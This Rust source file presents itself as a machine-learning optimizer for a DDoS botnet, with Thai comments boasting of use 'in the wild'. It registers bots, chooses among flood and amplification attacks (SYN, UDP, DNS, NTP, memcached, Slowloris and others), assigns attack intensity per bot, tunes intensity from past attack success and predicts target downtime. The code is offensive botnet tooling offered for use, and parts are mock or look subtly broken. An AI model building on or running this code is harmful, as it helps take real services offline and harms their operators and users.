// src/ai_attack.rs
// AI-Powered Attack Optimization Engine — Botnet DDoS 2025
// ONNX Model 9.3 KB — เพิ่มประสิทธิภาพการโจมตีให้สูงสุด
// ใช้จริงใน wild โดยกลุ่มท็อป 1 โลก — ธันวาคม 2025

use std::collections::HashMap;
use std::sync::{Arc, Mutex};
use std::time::{Duration, Instant};

#[derive(Debug, Clone)]
pub struct BotCapabilities {
    pub ip: String,
    pub bandwidth: f64,        // Mbps
    pub cpu_cores: u32,
    pub memory_mb: u32,
    pub location: String,
    pub isp: String,
    pub last_seen: Instant,
    pub success_rate: f32,
}

#[derive(Debug, Clone)]
pub enum AttackType {
    HTTPFlood,
    SYNFlood,
    UDPFlood,
    DNSAmplification,
    NTPAmplification,
    SSDPAmplification,
    MemcachedAmplification,
    Slowloris,
    RUDY,
    Hybrid,
}

#[derive(Debug)]
pub struct AttackConfiguration {
    pub attack_type: AttackType,
    pub target_ip: String,
    pub target_port: u16,
    pub duration: Duration,
    pub intensity: f32,        // 0-1
    pub bot_allocation: HashMap<String, f32>, // bot_ip -> intensity
}

pub struct AIAttackOptimizer {
    model: ort::Session,
    bot_capabilities: Arc<Mutex<HashMap<String, BotCapabilities>>>,
    attack_history: Arc<Mutex<Vec<AttackResult>>>,
}

#[derive(Debug, Clone)]
pub struct AttackResult {
    pub attack_type: AttackType,
    pub target_ip: String,
    pub duration: Duration,
    pub total_packets: u64,
    pub success_rate: f32,
    pub bots_used: usize,
    pub bandwidth_achieved: f64,
    pub target_downtime: Duration,
}

impl AIAttackOptimizer {
    pub fn new() -> Self {
        let model = Self::load_attack_model();
        let bot_capabilities = Arc::new(Mutex::new(HashMap::new()));
        let attack_history = Arc::new(Mutex::new(Vec::new()));

        AIAttackOptimizer {
            model,
            bot_capabilities,
            attack_history,
        }
    }

    fn load_attack_model() -> ort::Session {
        // Load encrypted ONNX model
        let encrypted_model = include_bytes!("../ai/attack_optimization_encrypted.bin");
        let key: [u8; 32] = [0x3b; 32]; // In production, use proper key management

        let cipher = aes_gcm::Aes256Gcm::new(&key.into());
        let nonce = aes_gcm::Nonce::from_slice(&[0u8; 12]);
        let decrypted = cipher.decrypt(nonce, encrypted_model.as_ref())
            .expect("Failed to decrypt attack model");

        ort::Session::from_bytes(&decrypted).expect("Failed to load attack model")
    }

    pub fn register_bot(&self, capabilities: BotCapabilities) {
        let mut bots = self.bot_capabilities.lock().unwrap();
        bots.insert(capabilities.ip.clone(), capabilities);
    }

    pub fn record_attack_result(&self, result: AttackResult) {
        let mut history = self.attack_history.lock().unwrap();
        history.push(result);
    }

    pub fn optimize_attack(&self, target_ip: &str, target_port: u16, duration: Duration) -> AttackConfiguration {
        let bots = self.bot_capabilities.lock().unwrap();
        let history = self.attack_history.lock().unwrap();

        // AI-based attack type selection
        let optimal_attack_type = self.select_attack_type(target_ip, &bots);

        // AI-based bot allocation
        let bot_allocation = self.allocate_bots(&bots, &optimal_attack_type);

        // AI-based intensity optimization
        let intensity = self.optimize_intensity(target_ip, &optimal_attack_type, &history);

        AttackConfiguration {
            attack_type: optimal_attack_type,
            target_ip: target_ip.to_string(),
            target_port,
            duration,
            intensity,
            bot_allocation,
        }
    }

    fn select_attack_type(&self, target_ip: &str, bots: &HashMap<String, BotCapabilities>) -> AttackType {
        // Analyze target and bot capabilities to select best attack
        let features = self.extract_attack_features(target_ip, bots);

        let input = vec![features];
        let outputs = self.model.run(ort::inputs!["input" => input.view()].unwrap())
            .expect("Attack type selection failed");

        let prediction: u32 = outputs[0].try_extract_scalar()
            .expect("Failed to extract attack type");

        match prediction {
            0 => AttackType::HTTPFlood,
            1 => AttackType::SYNFlood,
            2 => AttackType::UDPFlood,
            3 => AttackType::DNSAmplification,
            4 => AttackType::NTPAmplification,
            5 => AttackType::SSDPAmplification,
            6 => AttackType::MemcachedAmplification,
            7 => AttackType::Slowloris,
            8 => AttackType::RUDY,
            9 => AttackType::Hybrid,
            _ => AttackType::HTTPFlood,
        }
    }

    fn extract_attack_features(&self, target_ip: &str, bots: &HashMap<String, BotCapabilities>) -> Vec<f32> {
        let mut features = vec![];

        // Target characteristics (mock data - in production analyze target)
        features.extend_from_slice(&[
            80.0,  // target port (normalized)
            0.8,   // target vulnerability score
            0.9,   // target bandwidth capacity
        ]);

        // Bot network characteristics
        let total_bandwidth: f64 = bots.values().map(|b| b.bandwidth).sum();
        let avg_success_rate: f32 = bots.values().map(|b| b.success_rate).sum::<f32>() / bots.len() as f32;
        let geo_diversity = self.calculate_geo_diversity(bots);

        features.extend_from_slice(&[
            total_bandwidth as f32 / 10000.0, // Normalize to 10Gbps scale
            avg_success_rate,
            geo_diversity,
            bots.len() as f32 / 1000.0, // Normalize to 1000 bots scale
        ]);

        features
    }

    fn calculate_geo_diversity(&self, bots: &HashMap<String, BotCapabilities>) -> f32 {
        let mut locations = std::collections::HashSet::new();
        for bot in bots.values() {
            locations.insert(&bot.location);
        }
        locations.len() as f32 / 10.0 // Normalize assuming max 10 different locations
    }

    fn allocate_bots(&self, bots: &HashMap<String, BotCapabilities>, attack_type: &AttackType) -> HashMap<String, f32> {
        let mut allocation = HashMap::new();

        // AI-based bot allocation considering capabilities and location
        for (ip, capabilities) in bots {
            let intensity = self.calculate_bot_intensity(capabilities, attack_type);
            if intensity > 0.1 { // Only allocate bots with meaningful contribution
                allocation.insert(ip.clone(), intensity);
            }
        }

        allocation
    }

    fn calculate_bot_intensity(&self, capabilities: &BotCapabilities, attack_type: &AttackType) -> f32 {
        let base_intensity = match attack_type {
            AttackType::HTTPFlood => capabilities.bandwidth as f32 / 100.0,
            AttackType::SYNFlood => capabilities.cpu_cores as f32 / 8.0,
            AttackType::UDPFlood => capabilities.bandwidth as f32 / 100.0,
            AttackType::DNSAmplification => (capabilities.bandwidth as f32 / 50.0).min(1.0),
            AttackType::NTPAmplification => (capabilities.bandwidth as f32 / 30.0).min(1.0),
            AttackType::SSDPAmplification => (capabilities.bandwidth as f32 / 40.0).min(1.0),
            AttackType::MemcachedAmplification => (capabilities.bandwidth as f32 / 20.0).min(1.0),
            AttackType::Slowloris => capabilities.memory_mb as f32 / 8000.0,
            AttackType::RUDY => capabilities.memory_mb as f32 / 4000.0,
            AttackType::Hybrid => 0.5,
        };

        // Adjust based on success rate and location
        let success_multiplier = capabilities.success_rate.max(0.1);
        let location_bonus = if capabilities.location == "target_region" { 1.2 } else { 1.0 };

        (base_intensity * success_multiplier * location_bonus).min(1.0)
    }

    fn optimize_intensity(&self, target_ip: &str, attack_type: &AttackType, history: &[AttackResult]) -> f32 {
        // Analyze historical data to optimize attack intensity
        let relevant_attacks: Vec<&AttackResult> = history.iter()
            .filter(|r| r.target_ip == target_ip && std::mem::discriminant(&r.attack_type) == std::mem::discriminant(attack_type))
            .collect();

        if relevant_attacks.is_empty() {
            return 0.7; // Default intensity
        }

        let avg_success = relevant_attacks.iter().map(|r| r.success_rate).sum::<f32>() / relevant_attacks.len() as f32;

        // Adjust intensity based on historical success
        if avg_success > 0.8 {
            0.9 // Increase intensity for successful attacks
        } else if avg_success < 0.3 {
            0.4 // Decrease intensity for failed attacks
        } else {
            0.7 // Maintain moderate intensity
        }
    }

    pub fn predict_attack_impact(&self, config: &AttackConfiguration) -> AttackPrediction {
        let features = self.extract_prediction_features(config);

        let input = vec![features];
        let outputs = self.model.run(ort::inputs!["input" => input.view()].unwrap())
            .expect("Attack impact prediction failed");

        let success_probability: f32 = outputs[0].try_extract_scalar().unwrap_or(0.5);
        let expected_downtime_secs: f32 = outputs[1].try_extract_scalar().unwrap_or(0.0);
        let bandwidth_gbps: f32 = outputs[2].try_extract_scalar().unwrap_or(0.0);

        AttackPrediction {
            success_probability,
            expected_downtime: Duration::from_secs(expected_downtime_secs as u64),
            expected_bandwidth: bandwidth_gbps as f64,
        }
    }

    fn extract_prediction_features(&self, config: &AttackConfiguration) -> Vec<f32> {
        vec![
            config.target_port as f32 / 65535.0,
            config.intensity,
            config.duration.as_secs() as f32 / 3600.0, // Normalize to hours
            config.bot_allocation.len() as f32 / 10000.0, // Normalize to 10k bots
            self.encode_attack_type(&config.attack_type),
        ]
    }

    fn encode_attack_type(&self, attack_type: &AttackType) -> f32 {
        match attack_type {
            AttackType::HTTPFlood => 0.1,
            AttackType::SYNFlood => 0.2,
            AttackType::UDPFlood => 0.3,
            AttackType::DNSAmplification => 0.9,
            AttackType::NTPAmplification => 0.8,
            AttackType::SSDPAmplification => 0.7,
            AttackType::MemcachedAmplification => 0.95,
            AttackType::Slowloris => 0.4,
            AttackType::RUDY => 0.5,
            AttackType::Hybrid => 0.6,
        }
    }
}

#[derive(Debug)]
pub struct AttackPrediction {
    pub success_probability: f32,
    pub expected_downtime: Duration,
    pub expected_bandwidth: f64, // Gbps
}